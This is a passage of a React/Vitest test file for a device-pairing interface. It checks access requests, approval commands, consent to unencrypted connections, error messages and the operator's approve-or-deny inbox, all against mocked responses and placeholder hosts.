      .getByText('Approve using a terminal')
      .closest('details');
    expect(disclosure).not.toBeNull();
    expect((disclosure as HTMLDetailsElement).open).toBe(false);
    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 2_000,
    });
    const requestCall = fetchSpy.mock.calls[0];
    expect(new URL(String(requestCall?.[0])).pathname).toBe(
      '/.well-known/station/v1/pairing/access-request',
    );
    expect(JSON.parse(String(requestCall?.[1]?.body))).toMatchObject({
      deviceName: 'This device',
      clientInstanceId: expect.any(String),
    });
    expect(requestCall?.[1]).toMatchObject({ credentials: 'same-origin' });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({
        browserSession: true,
        credential: undefined,
        endpoint: window.location.origin,
      }),
    );
  });

  test('the waiting instruction names the device under the name the Station accepted it as', async () => {
    // The Station already holds `Station local UI`, so it accepts this request
    // as `Station local UI (2)`: the name its approver is shown.
    const fetchSpy = mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-taken',
            offerId: 'offer-taken',
            proof: 'proof-taken',
            requestId: 'request-taken',
            deviceName: 'Station local UI (2)',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      )
      .mockImplementation(() => new Promise(() => {}));
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.change(await screen.findByLabelText('Name this device'), {
      target: { value: 'Station local UI' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    await screen.findByText('Waiting for approval on this Station…');
    expect(JSON.parse(String(fetchSpy.mock.calls[0]?.[1]?.body))).toMatchObject(
      { deviceName: 'Station local UI' },
    );
    const instruction = document.querySelector(
      '.pairing-wait__instruction',
    )?.textContent;
    expect(instruction).toContain('“Station local UI (2)”');
    expect(instruction).not.toContain('“Station local UI”');
  });

  test('a code request waits under the name the Station accepted it as', async () => {
    mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            requestId: 'request-code-taken',
            offerId: 'offer-code-taken',
            deviceName: 'Phone (2)',
            scope: 'station:interactive',
            createdAt: Date.now(),
            expiresAt: Date.now() + 60_000,
            source: 'pairing-code',
            status: 'pending',
          },
          202,
        ),
      )
      .mockImplementation(() => new Promise(() => {}));
    render(
      <JoinDevicePairingPanel
        initialMode="manual"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    // The name is asked once the address has been checked.
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'https://remote.example.test' },
    });
    fireEvent.change(await screen.findByLabelText('Name this device'), {
      target: { value: 'Phone' },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    await waitFor(() =>
      expect(
        document.querySelector('.pairing-wait__instruction')?.textContent,
      ).toContain('“Phone (2)”'),
    );
  });

  /**
   * station#1711 — the approve command gets a real Copy affordance instead
   * of relying on the user selecting wrapped monospace text on a phone.
   */
  test('copies the exact, full approve command via the Clipboard API', async () => {
    setNativePairingExchangeTransport(
      () => new Promise(() => {}), // never resolves — stay in `pending`
    );
    mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-direct',
          offerId: 'offer-direct',
          proof: 'proof-direct',
          requestId: 'request-copy-me',
          expiresAt: Date.now() + 60_000,
        },
        202,
      ),
    );
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });

    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    await screen.findByText(
      'station environment access approve request-copy-me',
    );

    fireEvent.click(screen.getByRole('button', { name: 'Copy' }));

    await waitFor(() => expect(writeText).toHaveBeenCalledOnce());
    // The exact full command, byte for byte — never a visually-elided slice.
    expect(writeText).toHaveBeenCalledWith(
      'station environment access approve request-copy-me',
    );
    expect(await screen.findByText('Copied')).toBeTruthy();
  });

  test('falls back to a selected, un-truncated textarea when no Clipboard API is available, never document.execCommand', async () => {
    setNativePairingExchangeTransport(() => new Promise(() => {}));
    mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-direct',
          offerId: 'offer-direct',
          proof: 'proof-direct',
          requestId: 'request-fallback',
          expiresAt: Date.now() + 60_000,
        },
        202,
      ),
    );
    // Simulate a non-secure context: no Clipboard API at all.
    Object.assign(navigator, { clipboard: undefined });
    const execCommand = vi.fn();
    Object.assign(document, { execCommand });

    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    await screen.findByText(
      'station environment access approve request-fallback',
    );

    fireEvent.click(screen.getByRole('button', { name: 'Copy' }));

    const fallback = (await screen.findByLabelText(
      'Command to copy',
    )) as HTMLTextAreaElement;
    expect(fallback.value).toBe(
      'station environment access approve request-fallback',
    );
    expect(document.activeElement).toBe(fallback);
    expect(execCommand).not.toHaveBeenCalled();
  });

  test.each([
    [
      'phone app',
      { isTauri: true, isMobile: true, isDesktop: false },
      'this device',
    ],
    [
      'desktop app',
      { isTauri: true, isMobile: false, isDesktop: true },
      'this computer',
    ],
  ])(
    'the %s waiting screen asks to connect its own device, not a browser',
    async (_shell, platform, noun) => {
      publishCurrentDevicePlatform(platform);
      mockRequesterFetch()
        .mockResolvedValueOnce(
          response(
            {
              environmentId: 'environment-native-wait',
              offerId: 'offer-native-wait',
              proof: 'proof-native-wait',
              requestId: 'request-native-wait',
              expiresAt: Date.now() + 60_000,
            },
            202,
          ),
        )
        // The approval never arrives in this test: it stays on the waiting screen.
        .mockImplementation(() => new Promise<Response>(() => {}));
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          originIsStation={false}
          hostAppName="Station"
          onPaired={vi.fn()}
          onCancel={vi.fn()}
        />,
      );
      fireEvent.change(screen.getByLabelText('Station server address'), {
        target: { value: 'https://remote.example.test' },
      });
      fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
      await waitFor(() =>
        expect(
          document.querySelector('.pairing-wait__instruction'),
        ).toBeTruthy(),
      );
      const instruction =
        document.querySelector('.pairing-wait__instruction')?.textContent ?? '';
      expect(instruction).toMatch(new RegExp(`to connect ${noun}\\.$`));
      expect(instruction).not.toMatch(/browser/);
    },
  );

  test('native request-access collects a host address first and targets the entered host', async () => {
    const fetchSpy = mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-native',
            offerId: 'offer-native',
            proof: 'proof-native',
            requestId: 'request-native',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-native',
          device: {
            id: 'device-native',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential: 'issued-native-credential',
        }),
      );
    const onPaired = vi.fn();
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        originIsStation={false}
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );

    // The host-address step is presented up front instead of failing after the
    // fact against a non-Station origin.
    const hostInput = screen.getByLabelText('Station server address');
    fireEvent.change(hostInput, {
      target: { value: 'https://remote.example.test' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 2_000,
    });
    const requestCall = fetchSpy.mock.calls[0];
    const requestUrl = new URL(String(requestCall?.[0]));
    expect(requestUrl.origin).toBe('https://remote.example.test');
    expect(requestUrl.pathname).toBe(
      '/.well-known/station/v1/pairing/access-request',
    );
    expect(JSON.parse(String(requestCall?.[1]?.body))).toMatchObject({
      deviceName: 'This device',
      clientInstanceId: expect.any(String),
    });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({
        endpoint: 'https://remote.example.test',
        browserSession: false,
        credential: 'issued-native-credential',
      }),
    );
  });

  test('waits for async local persistence before completing pairing', async () => {
    mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-native',
            offerId: 'offer-native',
            proof: 'proof-native',
            requestId: 'request-native',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-native',
          device: {
            id: 'device-native',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential: 'issued-native-credential',
        }),
      );
    const persistence = deferred<void>();
    const onPaired = vi.fn(() => persistence.promise);
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        directEndpoint="https://remote.example.test"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 2_000,
    });
    expect(
      screen.getByText('Waiting for approval on this Station…'),
    ).toBeTruthy();

    await act(async () => {
      persistence.resolve();
      await persistence.promise;
    });

    await waitFor(() =>
      expect(
        screen.queryByText('Waiting for approval on this Station…'),
      ).toBeNull(),
    );
    expect(screen.getByRole('button', { name: 'Request access' })).toBeTruthy();
  });

  test('reports async local persistence failure instead of waiting forever', async () => {
    mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-native',
            offerId: 'offer-native',
            proof: 'proof-native',
            requestId: 'request-native',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-native',
          device: {
            id: 'device-native',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential: 'issued-native-credential',
        }),
      );
    const onPaired = vi.fn(async () => {
      throw new Error('vault write failed');
    });
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        directEndpoint="https://remote.example.test"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    expect(await screen.findByText('Pairing interrupted')).toBeTruthy();
    expect(
      screen.queryByText('Waiting for approval on this Station…'),
    ).toBeNull();
  });

  test.each([
    'http://100.64.0.21:3492',
    'http://localhost:4591',
    'http://127.example.test:4591',
  ])(
    'direct HTTP requests to %s require consent and do not duplicate an in-flight request',
    async (endpoint) => {
      const pendingRequest = deferred<Response>();
      const fetchSpy = mockRequesterFetch().mockReturnValueOnce(
        pendingRequest.promise,
      );
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          originIsStation={false}
          directEndpoint={endpoint}
          onPaired={vi.fn()}
          onCancel={vi.fn()}
        />,
      );
      const button = screen.getByRole('button', { name: 'Request access' });
      fireEvent.click(button);
      expect(fetchSpy).not.toHaveBeenCalled();
      fireEvent.click(
        screen.getByRole('checkbox', {
          name: 'Allow an unencrypted connection',
        }),
      );
      fireEvent.click(button);
      fireEvent.click(button);
      await waitFor(() => expect(fetchSpy).toHaveBeenCalledTimes(1));
      expect(
        screen
          .getByRole('button', { name: 'Sending request…' })
          .hasAttribute('disabled'),
      ).toBe(true);
      await act(async () =>
        pendingRequest.resolve(response({ error: 'rate_limited' }, 429)),
      );
      expect((await screen.findByRole('alert')).textContent).toContain(
        'Too many access requests',
      );
      expect(
        screen.getByRole('button', { name: 'Retry' }).hasAttribute('disabled'),
      ).toBe(false);
      localStorage.removeItem(
        'station-http-development:http://100.64.0.21:3492',
      );
    },
  );

  test.each([
    [
      'constructor',
      'The Station takes access requests only from its own address, so nothing was sent. Open remote.example.test and ask there, or use a code from the Station.',
    ],
    [
      'insufficient_scope',
      'This Station refused this access request. Ask its operator to review permissions.',
    ],
    [
      'identity_credential_quota_reached',
      'This Station has already granted you as many devices as it allows. Remove one in Manage Station › Devices with access, then try again.',
    ],
  ])(
    'direct access explains %s without blaming the app address',
    async (code, message) => {
      const request = mockRequesterFetch().mockResolvedValue(
        response({ error: { code } }, 403),
      );
      const onPending = vi.fn();
      const onPaired = vi.fn();
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          directEndpoint="https://remote.example.test"
          onApprovalPending={onPending}
          onPaired={onPaired}
          onCancel={vi.fn()}
        />,
      );
      fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
      expect((await screen.findByRole('alert')).textContent).toContain(message);
      expect(onPending).not.toHaveBeenCalled();
      expect(onPaired).not.toHaveBeenCalled();
      expect(request).toHaveBeenCalledTimes(1);
    },
  );

  test('native request-access explains an unreachable host and offers retry', async () => {
    mockRequesterFetch().mockRejectedValueOnce(
      new TypeError('network unavailable'),
    );
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        originIsStation={false}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'https://remote.example.test' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    expect(
      await screen.findByText(
        'Could not reach the Station at that address. Check that it is running and that this device can reach it.',
      ),
    ).toBeTruthy();
    expect(document.body.textContent).not.toContain('network unavailable');
    expect(screen.getAllByRole('alert')).toHaveLength(1);
    expect(screen.getByRole('button', { name: 'Retry' })).toBeTruthy();
  });

  test('defaults the device name from userAgentData high-entropy values while staying editable', async () => {
    Object.defineProperty(window.navigator, 'userAgentData', {
      configurable: true,
      value: {
        brands: [
          { brand: 'Not.A/Brand', version: '8' },
          { brand: 'Chromium', version: '125' },
          { brand: 'Google Chrome', version: '125' },
        ],
        mobile: false,
        platform: 'macOS',
        getHighEntropyValues: async () => ({
          model: '',
          platform: 'macOS',
          brands: [{ brand: 'Google Chrome', version: '125' }],
        }),
      },
    });
    try {
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          onPaired={vi.fn()}
          onCancel={vi.fn()}
        />,
      );

      const input = (await screen.findByLabelText(
        'Name this device',
      )) as HTMLInputElement;
      await waitFor(() => expect(input.value).toBe('Mac · Chrome'));

      fireEvent.change(input, { target: { value: 'My renamed device' } });
      expect(input.value).toBe('My renamed device');
    } finally {
      delete (window.navigator as { userAgentData?: unknown }).userAgentData;
    }
  });

  test('never overwrites a device name the user already edited before UA detection resolves', async () => {
    const deferredHighEntropy = deferred<{
      model: string;
      platform: string;
      brands: Array<{ brand: string; version: string }>;
    }>();
    Object.defineProperty(window.navigator, 'userAgentData', {
      configurable: true,
      value: {
        brands: [],
        mobile: false,
        platform: 'macOS',
        getHighEntropyValues: async () => deferredHighEntropy.promise,
      },
    });
    try {
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          onPaired={vi.fn()}
          onCancel={vi.fn()}
        />,
      );

      const input = (await screen.findByLabelText(
        'Name this device',
      )) as HTMLInputElement;
      fireEvent.change(input, { target: { value: 'Typed before detection' } });

      await act(async () => {
        deferredHighEntropy.resolve({
          model: '',
          platform: 'macOS',
          brands: [{ brand: 'Google Chrome', version: '125' }],
        });
        await deferredHighEntropy.promise;
        await Promise.resolve();
      });

      expect(input.value).toBe('Typed before detection');
    } finally {
      delete (window.navigator as { userAgentData?: unknown }).userAgentData;
    }
  });

  test('hands device-name authority to the user on focus before delayed UA detection resolves', async () => {
    const deferredHighEntropy = deferred<{
      model: string;
      platform: string;
      brands: Array<{ brand: string; version: string }>;
    }>();
    Object.defineProperty(window.navigator, 'userAgentData', {
      configurable: true,
      value: {
        brands: [],
        mobile: false,
        platform: 'macOS',
        getHighEntropyValues: async () => deferredHighEntropy.promise,
      },
    });
    try {
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          onPaired={vi.fn()}
          onCancel={vi.fn()}
        />,
      );

      const input = (await screen.findByLabelText(
        'Name this device',
      )) as HTMLInputElement;
      fireEvent.focus(input);

      await act(async () => {
        deferredHighEntropy.resolve({
          model: '',
          platform: 'macOS',
          brands: [{ brand: 'HeadlessChrome', version: '151' }],
        });
        await deferredHighEntropy.promise;
        await Promise.resolve();
      });

      expect(input.value).toBe('This device');
      fireEvent.change(input, { target: { value: 'Phone E2E' } });
      expect(input.value).toBe('Phone E2E');
    } finally {
      delete (window.navigator as { userAgentData?: unknown }).userAgentData;
    }
  });

  test.each([
    { reason: undefined, text: 'The Station declined this access request.' },
    { reason: 'match_mismatch', text: 'Number didn’t match' },
  ])(
    'stops polling after direct access is denied ($reason)',
    async ({ reason, text }) => {
      const fetchMock = mockRequesterFetch()
        .mockResolvedValueOnce(
          response(
            {
              environmentId: 'environment-denied',
              offerId: 'offer-denied',
              proof: 'proof-denied',
              requestId: 'request-denied',
              expiresAt: Date.now() + 60_000,
            },
            202,
          ),
        )
        .mockResolvedValueOnce(
          response({ error: 'request_denied', reason }, 403),
        );
      const onPaired = vi.fn();
      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          onPaired={onPaired}
          onCancel={vi.fn()}
        />,
      );

      fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

      expect(await screen.findByText(text)).toBeTruthy();
      expect(screen.queryByText('482 913')).toBeNull();
      if (reason)
        expect(screen.getByRole('button', { name: 'Ask again' })).toBeTruthy();
      expect(onPaired).not.toHaveBeenCalled();
      expect(fetchMock).toHaveBeenCalledTimes(2);
    },
  );

  test('explains a server-expired direct request without generic pairing advice', async () => {
    mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-expired',
            offerId: 'offer-expired',
            proof: 'proof-expired',
            requestId: 'request-expired',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      )
      .mockResolvedValueOnce(response({ error: 'offer_expired' }, 410));
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    expect(await screen.findByText('This request has expired')).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Ask again' })).toBeTruthy();
  });

  test('shows request expiry and lets an owner deny from the host inbox', async () => {
    let denied = false;
    const request = {
      requestId: 'request-host-deny',
      offerId: 'offer-host-deny',
      deviceName: 'Unknown browser',
      scope: 'station:interactive',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'same-origin',
      status: 'pending',
    };
    const fetchSpy = vi
      .spyOn(globalThis, 'fetch')
      .mockImplementation(async (input, init) => {
        const path = new URL(String(input)).pathname;
        if (
          path === `/api/pairing/requests/${request.requestId}` &&
          init?.method === 'DELETE'
        ) {
          denied = true;
          return response({ ...request, status: 'denied' });
        }
        if (path === '/api/pairing/requests') {
          return response({ requests: denied ? [] : [request] });
        }
        if (path === '/api/pairing/devices') return response({ devices: [] });
        return response({ error: 'unexpected' }, 500);
      });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );

    expect(await screen.findByText('Unknown browser')).toBeTruthy();
    expect(
      screen.getByText('Requested from this Station address'),
    ).toBeTruthy();
    expect(screen.getByText(/Expires in/)).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Deny' }));
    await waitFor(() =>
      expect(screen.queryByText('Unknown browser')).toBeNull(),
    );
    expect(fetchSpy).toHaveBeenCalledWith(
      new URL(
        'https://station.example.test/api/pairing/requests/request-host-deny',
      ),
      expect.objectContaining({
        method: 'DELETE',
        headers: expect.objectContaining({
          Authorization: 'Bearer operator-credential',
        }),
      }),
    );
  });

  test('#2898: the host panel offers Stop now on a session a revoke left running unconfined', async () => {
    const posts: Array<{ path: string; body: unknown; auth: string | null }> =
      [];
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests') return response({ requests: [] });
      if (path === '/api/pairing/devices')
        return response({
          devices: [
            {
              id: 'abc',
              name: 'Pixel 9',
              scope: 'station:interactive',
              kind: 'device',
              createdAt: Date.now() - 86_400_000,
              activityTracking: 'tracked-since-issued',
              lastSeenFrom: null,
              usageCount: 0,
              lastActiveDay: null,
              revokedAt: null,
              revocation: { state: 'not-revoked' },
            },
          ],
        });
      if (path === '/api/pairing/devices/abc' && init?.method === 'DELETE')
        return response({
          id: 'abc',
          fullAccessRevocation: {
            cause: 'device-revoked',
            reset: [],
            stillFullAccess: [],
            reconfined: [],
            stillUnconfined: [
              {
                conversationId: 'conversation:running',
                title: 'Deploy',
                sessionId: 'session-running',
                until: 'next-turn',
              },
            ],
            unattributedHostStarts: { sessions: [], total: 0 },
          },
        });
      if (path === '/api/orchestration/commands' && init?.method === 'POST') {
        posts.push({
          path,
          body: JSON.parse(String(init.body)),
          auth: new Headers(init.headers).get('Authorization'),
        });
        return response({ success: true });
      }
      return response({ error: 'unexpected' }, 500);
    });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(
      await screen.findByRole('button', { name: 'Remove Pixel 9' }),
    );
    fireEvent.click(screen.getByRole('button', { name: 'Confirm' }));
    fireEvent.click(
      await screen.findByRole('button', { name: 'Stop Deploy now' }),
    );

    await waitFor(() =>
      expect(
        screen.getByTestId('full-access-revocation').textContent,
      ).toContain(
        'Deploy conversation:running, stopped: its next start runs confined.',
      ),
    );
    expect(posts).toEqual([
      {
        path: '/api/orchestration/commands',
        body: { type: 'stopSession', threadId: 'session-running' },
        auth: 'Bearer operator-credential',
      },
    ]);
  });

  test('offers no elevated choice on the owner’s own device while it may open a terminal', async () => {
    const request = {
      requestId: 'request-own',
      offerId: 'offer-own',
      deviceName: 'Casey phone',
      scope:
        'orchestration:read orchestration:operate terminal:operate coding:exec approval:full-access',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'same-origin',
      status: 'pending',
      deviceOwner: 'operator',
      ownDeviceActsAsOwner: true,
    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    expect(await screen.findByText('everything you can do here')).toBeTruthy();
    expect(screen.queryByText(/Approving grants only/)).toBeNull();
    fireEvent.click(screen.getByText('Change'));
    expect(screen.queryByRole('checkbox', { name: /Run commands/ })).toBeNull();
    // Without a terminal the two are a real choice, and start off.
    fireEvent.click(screen.getByRole('checkbox', { name: /^Terminal/ }));
    expect(screen.queryByText('everything you can do here')).toBeNull();
    expect(
      screen.getByRole('checkbox', { name: /Run commands/ }),
    ).toHaveProperty('checked', false);
    expect(
      screen.getByRole('checkbox', { name: /Skip approval prompts/ }),
    ).toHaveProperty('checked', false);
  });

  test('says what a request asks for, leaves the elevated grant unticked, and Approve sends what is kept', async () => {
    const request = {
      requestId: 'request-trim',
      offerId: 'offer-trim',
      deviceName: 'Casey phone',
      scope:
        'orchestration:read orchestration:operate terminal:operate approval:full-access',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'same-origin',
      status: 'pending',
    };
    const confirms: unknown[] = [];
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests/request-trim/confirm') {
        confirms.push(init?.body ? JSON.parse(String(init.body)) : null);
        return response({ ...request, status: 'confirmed' });
      }
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );

    expect(await screen.findByText(/Casey phone asks for/)).toBeTruthy();
    expect(
      screen.getByText('Read, Operate, Terminal, Skip approval prompts'),
    ).toBeTruthy();
    fireEvent.click(screen.getByText('Change'));
    const skipPrompts = screen.getByRole('checkbox', {
      name: /Skip approval prompts/,
    }) as HTMLInputElement;
    // Off until somebody ticks it.
    expect(skipPrompts.checked).toBe(false);
    expect(screen.getByText('Read, Operate, Terminal')).toBeTruthy();
    enterMatchNumber();
    fireEvent.click(screen.getByRole('button', { name: 'Approve' }));

    await waitFor(() =>
      expect(confirms).toEqual([
        {
          scope: 'orchestration:read orchestration:operate terminal:operate',
          matchNumber: MATCH_NUMBER,
        },
      ]),
    );
  });

  test.each([
    [
      'owner_login_unconfirmed',
      'Station doesn’t know yet whether this device is yours. Answer that under Needs you on Station’s computer, then try again.',
    ],
    [
      'approval_requires_operator',
      "Only this Station's operator can grant Skip approval prompts. Untick it under Change, or run this on the Station: npx @kontourai/station-cli@nightly environment access approve request-kept --scope=orchestration:read,orchestration:operate,terminal:operate,approval:full-access. It asks for the number the device shows.",
    ],
  ])(
    'shows the remedy for %s even with an elevated grant',
    async (error, remedy) => {
      const request = {
        requestId: 'request-kept',
        offerId: 'offer-kept',
        deviceName: 'Casey phone',
        scope:
          'orchestration:read orchestration:operate terminal:operate approval:full-access',
        createdAt: Date.now(),
        expiresAt: Date.now() + 60_000,
        source: 'same-origin',
        status: 'pending',
      };
      vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
        const path = new URL(String(input)).pathname;
        if (path === '/api/pairing/requests/request-kept/confirm')
          return response(
            {
              error,
              operatorCli: 'npx @kontourai/station-cli@nightly',
            },
            403,
          );
        if (path === '/api/pairing/requests')
          return response({ requests: [request] });
        if (path === '/api/pairing/devices') return response({ devices: [] });
        return response({ error: 'unexpected' }, 500);
      });
      render(
        <HostDevicePairingPanel
          apiBase="https://station.example.test"
          publicEndpoint="https://station.public.test"
          getCredential={() => 'approver-credential'}
          onCancel={vi.fn()}
        />,
      );
      expect(await screen.findByText(/Casey phone asks for/)).toBeTruthy();
      fireEvent.click(screen.getByText('Change'));
      fireEvent.click(
        screen.getByRole('checkbox', { name: /Skip approval prompts/ }),
      );
      enterMatchNumber();
      fireEvent.click(screen.getByRole('button', { name: 'Approve' }));
      expect(await screen.findByText(remedy)).toBeTruthy();
    },
  );

  test('a passkey approval remains pending and offers the review link', async () => {
    const pending = {
      requestId: 'request-review',
      numberEntry: 'passkey-page',
      offerId: 'offer-review',
      deviceName: 'New browser',
      scope: 'orchestration:read coding:exec',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'same-origin',
      status: 'pending',
    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests/request-review/confirm')
        return response(
          {
            status: 'step_up_required',
            transaction: {
              id: 'review',
              reviewUrl: 'https://station.example.test:8443/consent/review',
              expiresAt: Date.now() + 60_000,
            },
          },
          202,
        );
      if (path === '/api/pairing/requests')
        return response({ requests: [pending] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      throw new Error(`unexpected fetch ${path}`);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'device'}
        onCancel={vi.fn()}
      />,
    );
    await screen.findByText(/New browser asks for/);
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
    expect(
      await screen.findByText('Approval is pending passkey confirmation.'),
    ).toBeTruthy();
    expect(
      screen
        .getByRole('link', { name: 'Review and confirm with passkey' })
        .getAttribute('href'),
    ).toBe('https://station.example.test:8443/consent/review');
    pending.status = 'confirmed';
    await waitFor(
      () =>
        expect(
          screen.queryByText('Approval is pending passkey confirmation.'),
        ).toBeNull(),
      { timeout: 3000 },
    );
  });

  test('names the host CLI when this Station refuses the approval (station#1490)', async () => {
    const request = {
      requestId: 'request-refused',
      offerId: 'offer-refused',
      deviceName: 'Second browser',
      scope: 'station:interactive',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'same-origin',
      status: 'pending',
    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (
        path === '/api/pairing/requests/request-refused/confirm' &&
        init?.method === 'POST'
      ) {
        // What a same-machine approval gets from a session presenting no
        // credential: the guard refuses, and this copy is the only place the
        // operator is told what to do instead.
        return response(
          {
            error: 'approval_requires_operator',
            operatorCli: 'npx @kontourai/station-cli@nightly',
          },
          403,
        );
      }
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => undefined}
        onCancel={vi.fn()}
      />,
    );

    expect(await screen.findByText('Second browser')).toBeTruthy();
    enterMatchNumber();
    fireEvent.click(screen.getByRole('button', { name: 'Approve' }));

    // `--force` matches the CLI's own guidance: without it a non-interactive
    // shell refuses, and the operator is left staring at a second error. The
    // command is the one this Station's refusal names (a nightly here).
    expect(
      await screen.findByText(
        /Run this on the Station: npx @kontourai\/station-cli@nightly environment access approve request-refused/,
      ),
    ).toBeTruthy();
    // The request must stay in the inbox — the refusal is not a removal.
    expect(screen.getByText('Second browser')).toBeTruthy();
  });

  test('a refused person-binding approval is not told to untick: unticking would not help', async () => {
    const request = {
      requestId: 'request-person',
      offerId: 'offer-person',
      deviceName: 'Laptop browser',
      scope:
        'orchestration:read orchestration:operate terminal:operate approval:full-access',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'tailnet',
      requester: {
        provider: 'tailscale-serve',
        login: 'casey@example.test',
        displayName: 'Casey',
      },
      status: 'pending',
